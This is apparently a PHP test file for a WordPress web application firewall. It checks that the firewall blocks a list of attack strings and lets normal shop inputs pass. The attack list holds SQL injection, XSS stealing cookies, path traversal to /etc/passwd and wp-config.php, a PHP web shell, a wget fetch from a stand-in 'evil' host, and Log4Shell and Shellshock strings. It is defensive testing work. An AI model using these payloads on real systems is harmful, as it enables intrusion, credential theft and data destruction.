<?php
require __DIR__ . '/bootstrap.php';
use FGShield\Firewall;

$fw = Firewall::instance();
function inputs( $target, $value ) {
	$base = array( 'path' => array(), 'query' => array(), 'body' => array(), 'cookie' => array(), 'ua' => array() );
	$base[ $target ] = array( 'x' => Firewall::normalize( $value ) );
	return $base;
}

echo "Angriffe (müssen erkannt werden):\n";
$attacks = array(
	array( 'query', "1' UNION SELECT user_pass FROM wp_users--" ),
	array( 'query', '1/**/UNION/**/SELECT/**/1,2,3' ),
	array( 'query', "1%2527%2520OR%25201%253D1" ),
	array( 'query', "admin' or '1'='1" ),
	array( 'query', "1) AND SLEEP(5)" ),
	array( 'query', "1') or ('1'='1" ),
	array( 'query', "x' or ascii(substr(user(),1,1))>64--" ),
	array( 'body', "x' AND extractvalue(1,concat(0x7e,version()))" ),
	array( 'query', '1; DROP TABLE wp_users' ),
	array( 'query', '1 and (select 1 from information_schema.tables)' ),
	array( 'query', '<script>alert(1)</script>' ),
	array( 'body', '<img src=x onerror=alert(document.cookie)>' ),
	array( 'query', '"><svg/onload=confirm(1)>' ),
	array( 'query', 'javascript:alert(1)' ),
	array( 'query', '&#x3C;script&#x3E;' ),
	array( 'body', '<script>' ),
	array( 'query', '../../../../etc/passwd' ),
	array( 'query', '..%252f..%252f..%252fwp-config.php' ),
	array( 'query', 'php://filter/convert.base64-encode/resource=index.php' ),
	array( 'query', 'http://evil.example/shell.txt?' ),
	array( 'body', "<?php system(\$_GET['c']); ?>" ),
	array( 'query', '; wget http://evil/x.sh' ),
	array( 'query', '`id`' ),
	array( 'query', '| cat /etc/passwd' ),
	array( 'ua', '${jndi:ldap://evil/a}' ),
	array( 'ua', '() { :; }; /bin/bash -c id' ),
	array( 'ua', 'sqlmap/1.7.2#stable (https://sqlmap.org)' ),
	array( 'ua', 'WPScan v3.8.22 (https://wpscan.com/wordpress-security-scanner)' ),
	array( 'cookie', 'O:8:"stdClass":1:{s:1:"a";s:1:"b";}' ),
	array( 'path', '/.env' ),
	array( 'path', '/.git/config' ),
	array( 'path', '/wp-config.php.bak' ),
	array( 'path', '/backup.sql.gz' ),
	array( 'path', '/wp-content/uploads/2024/05/shell.php' ),
	array( 'path', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php' ),
	array( 'path', '/phpmyadmin/' ),
);
foreach ( $attacks as $a ) {
	$hit = $fw->evaluate( inputs( $a[0], $a[1] ) );
	check( null !== $hit, sprintf( '%-6s %-55s → %s', $a[0], substr( $a[1], 0, 55 ), $hit ? $hit['id'] : '-' ) );
}

echo "\nNormale Eingaben (dürfen NICHT blockieren):\n";
$benign = array(
	array( 'query', 'Wash & Curl Shampoo' ),
	array( 'query', 'Royals Trikot Größe L' ),
	array( 'body', "Bitte das Trikot mit Nummer 12 bedrucken, Name: O'Brien. Danke!" ),
	array( 'body', "Can you select (from the list below) the right size and ship it?" ),
	array( 'body', "Price is 10 € and shipping is free; I'd like it by Friday." ),
	array( 'body', "It's great - I'd order again. The \"best\" and cheapest merch!" ),
	array( 'body', 'Mein System (Windows) zeigt einen Fehler, exec time ist hoch.' ),
	array( 'body', 'Lieferung an: Musterstr. 1, 14467 Potsdam; Tel +49 331 123456' ),
	array( 'body', 'Rock & Roll and (more) or less = fun' ),
	array( 'query', 'redirect_to=https://shop.example.de/wp-admin/&reauth=1' ),
	array( 'query', 'post_type=product&orderby=price&order=desc' ),
	array( 'query', 'add-to-cart=123&quantity=2' ),
	array( 'query', 's=union berlin trikot' ),
	array( 'body', 'Hallo, ich hätte gern 3x <b>Cap</b> in Schwarz.' ),
	array( 'body', 'Email: max.mustermann@example.de' ),
	array( 'body', 'Please confirm my order #12345 asap' ),
	array( 'body', 'Rabattcode: ROYALS-2026; Zahlung per PayPal' ),
	array( 'cookie', 'a:2:{i:0;s:3:"foo";i:1;s:3:"bar";}' ),
	array( 'path', '/shop/trikot-home-2026/' ),
	array( 'path', '/wp-content/uploads/2026/05/logo.png' ),
	array( 'path', '/.well-known/acme-challenge/abc123' ),
	array( 'path', '/wp-json/wc/store/v1/cart' ),
	array( 'ua', 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1' ),
	array( 'query', 'utm_source=newsletter&utm_medium=email&utm_campaign=gameday' ),
	array( 'body', 'Ich bin 100% zufrieden & bestelle wieder' ),
);
foreach ( $benign as $b ) {
	$hit = $fw->evaluate( inputs( $b[0], $b[1] ) );
	check( null === $hit, sprintf( '%-6s %-55s %s', $b[0], substr( $b[1], 0, 55 ), $hit ? '→ ' . $hit['id'] . ' [' . $hit['match'] . ']' : '' ) );
}

echo "\nPasswortfelder werden ignoriert:\n";
$_GET = array(); $_POST = array( 'pwd' => "x' or 1=1 --", 'log' => 'micha' ); $_COOKIE = array();
$_SERVER['REQUEST_URI'] = '/wp-login.php'; $_SERVER['HTTP_USER_AGENT'] = 'Mozilla/5.0';
check( null === $fw->evaluate( $fw->collect_inputs() ), 'pwd-Feld mit SQL-Zeichen erlaubt' );
$_POST = array( 'log' => "admin' or '1'='1" );
check( null !== $fw->evaluate( $fw->collect_inputs() ), 'log-Feld mit SQLi blockiert' );
done();
